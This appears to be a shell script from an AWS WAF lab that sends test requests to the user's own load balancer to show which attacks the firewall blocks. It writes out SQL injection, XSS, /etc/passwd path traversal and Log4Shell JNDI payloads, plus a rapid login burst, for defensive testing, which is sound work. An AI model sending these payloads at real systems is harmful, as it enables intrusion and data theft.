#!/usr/bin/env bash
# Send harmless test requests to YOUR lab ALB and show what AWS WAF does with each one.
#   ./attack-sim.sh           one request per attack type
#   ./attack-sim.sh login     200 requests to /login (about 40 seconds) to trigger the rate-based rule
# The target always comes from .lab113.env. Never test systems you don't own. This is NOT a DDoS test:
# DDoS simulations on AWS need an approved partner (see 02-aws-shield/notes.md).
set -euo pipefail
CLI_DIR="$(cd "$(dirname "$0")" && pwd)"
[ -f "$CLI_DIR/.lab113.env" ] || { echo "Run waf-lab.sh first."; exit 1; }
# shellcheck disable=SC1091
source "$CLI_DIR/.lab113.env"
URL="http://$ALB_DNS"
# After Lab 3 the ALB wants a secret header (origin lock). Send it if it exists.
HDR=()
[ -n "${ORIGIN_SECRET:-}" ] && HDR=(-H "X-Origin-Verify: $ORIGIN_SECRET")

# try "description" curl-args... : prints the HTTP status code
try() {
  local what="$1"; shift
  local code
  code=$(curl -s -o /dev/null -m 10 -w '%{http_code}' ${HDR[@]+"${HDR[@]}"} "$@" || true)
  printf '  %-46s %s\n' "$what" "$code"
}

if [ "${1:-}" = "login" ]; then
  echo "200 requests to /login (limit: 50 per 60 seconds per IP)"
  for i in $(seq 1 200); do
    code=$(curl -s -o /dev/null -m 10 -w '%{http_code}' ${HDR[@]+"${HDR[@]}"} -X POST -d "user=priya&try=$i" "$URL/login" || true)
    echo "$code"
    sleep 0.15
  done | sort | uniq -c
  echo "200 = passed, 429 = blocked by rate-limit-login. AWS WAF needs some seconds to notice, so the first ones pass."
  exit 0
fi

BIG="$(mktemp)"; trap 'rm -f "$BIG"' EXIT
head -c 12000 /dev/zero | tr '\0' 'a' > "$BIG"     # a 12 KB "photo"

echo "Target: $URL"
try "normal: product page"                 "$URL/products/42"
try "normal: search for shoes"             "$URL/search?q=running+shoes"
try "SQL injection in the query string"    -G --data-urlencode "id=1' OR '1'='1' UNION SELECT card FROM payments--" "$URL/products"
try "cross-site scripting (XSS)"           -G --data-urlencode "q=<script>alert(document.cookie)</script>" "$URL/search"
try "path traversal (local file inclusion)" -G --data-urlencode "file=../../../../etc/passwd" "$URL/download"
# shellcheck disable=SC2016  # the ${jndi...} text must stay literal
try "Log4Shell string in a header"         -H 'X-Api-Version: ${jndi:ldap://example.com/a}' "$URL/"
try "no User-Agent header"                 -H 'User-Agent:' "$URL/"
try "12 KB body on checkout"               -X POST --data-binary "@$BIG" "$URL/api/checkout"
try "12 KB photo on /api/reviews/photos"   -X POST --data-binary "@$BIG" "$URL/api/reviews/photos"
echo "200 = reached the ALB, 403 = blocked by AWS WAF (or by the ALB origin lock after Lab 3)"
